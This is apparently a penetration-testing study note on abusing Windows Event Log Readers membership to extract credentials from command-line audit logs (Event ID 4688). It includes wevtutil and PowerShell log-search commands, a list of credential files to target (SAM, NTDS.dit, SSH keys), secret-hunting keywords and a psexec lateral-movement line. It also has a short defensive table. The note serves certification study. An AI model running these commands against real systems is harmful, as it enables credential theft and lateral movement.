```markdown
---
tags:
  - cpts
  - penetration-testing
  - event-log-readers-exploitation
date: "2023-10-18"
status: complete
difficulty: intermediate
---

# Event Log Readers Group Exploitation

> **🎯 Objective:** Understand how to exploit the Event Log Readers group to extract sensitive information from Windows event logs.

---

## 📋 Overview

The Event Log Readers group members have permission to access Windows event logs, particularly the Security event log. When process creation auditing is enabled, command line arguments are logged as Event ID 4688, potentially exposing sensitive information such as passwords, usernames, and authentication credentials passed as command-line parameters.

**Key Concepts:**
- Process Creation Auditing
- Event ID 4688
- Security Implications

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Verify group membership
net localgroup "Event Log Readers"
whoami /groups
```

### Service-Specific Enumeration
```bash
# Check event logs for sensitive data
wevtutil qe Security /rd:true /f:text | findstr "/user"
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'} | Select-Object @{name='CommandLine';expression={ $_.Properties[8].Value }}
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Event Log Readers group membership | Exposure of sensitive command-line history | High |
| Process creation auditing enabled | Exposes embedded credentials in command lines | Medium |
| Command line logging configured (Event ID 4688) | Reveals process creation details with arguments | Low |

### Misconfiguration Checklist
- [ ] Event Log Readers group membership verified
- [ ] Process creation auditing enabled on target
- [ ] Command line logging configured (Event ID 4688)
- [ ] Network/RDP access to target system

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: wevtutil Search
```bash
# Search for /user patterns in Security log
wevtutil qe Security /rd:true /f:text | findstr "/user"
```

### Attack Vector 2: PowerShell Analysis of Event ID 4688
```powershell
# Filter Event ID 4688 with /user pattern
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'} | Select-Object @{name='CommandLine';expression={ $_.Properties[8].Value }}
```

### Attack Vector 3: Alternative Log Sources
```bash
# Check PowerShell logs (accessible to unprivileged users)
Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" | where { $_.Message -like '*password*' }
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Parse command lines for embedded credentials
wevtutil qe Security /rd:true /f:text | findstr "net use"
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*password*'} | Select-Object @{name='CommandLine';expression={ $_.Properties[8].Value }}
```

### Persistence & Lateral Movement
```bash
# Use discovered credentials for lateral movement
psexec \\target -u mary -p [PASSWORD] cmd.exe
```

---

## 🗺️ Exam Mental Model

```text
Event Log Readers -> Process Creation Auditing (4688) -> Command Line Logging -> Credential Exposure
```

> [!SUCCESS] Event Log Readers Rule of Thumb
> Use `wevtutil` and `Get-WinEvent` to search for sensitive information in event logs.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Exploitation via Event Log Readers group membership | Monitor for unusual access patterns (Event IDs 1102, 4656) | Implement strict log retention policies and monitor group modifications |
| Process creation auditing enabled | Look for command-line pattern-based searches | Use credential managers instead of embedding credentials in scripts |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Event Log Readers membership provides access to sensitive command-line history.
> 2. Process creation auditing often exposes embedded credentials.
> 3. `wevtutil` and `Get-WinEvent` are primary analysis tools.
> 4. Command-line passwords are common in enterprise environments.
> 5. PowerShell logs may contain additional sensitive information.
> 6. Pattern-based searches effectively identify credential exposure.

---

## 🔗 Related Topics

- [[process-auditing]]
- [[event-log-analysis]]
- [[credential-exposure]]

---

## 🧪 Practice

- [ ] HTB Room: Event Log Readers
- [ ] CTF Challenge: Credential Exposure via Logs
- [ ] Reproduce exploit manually without tools
```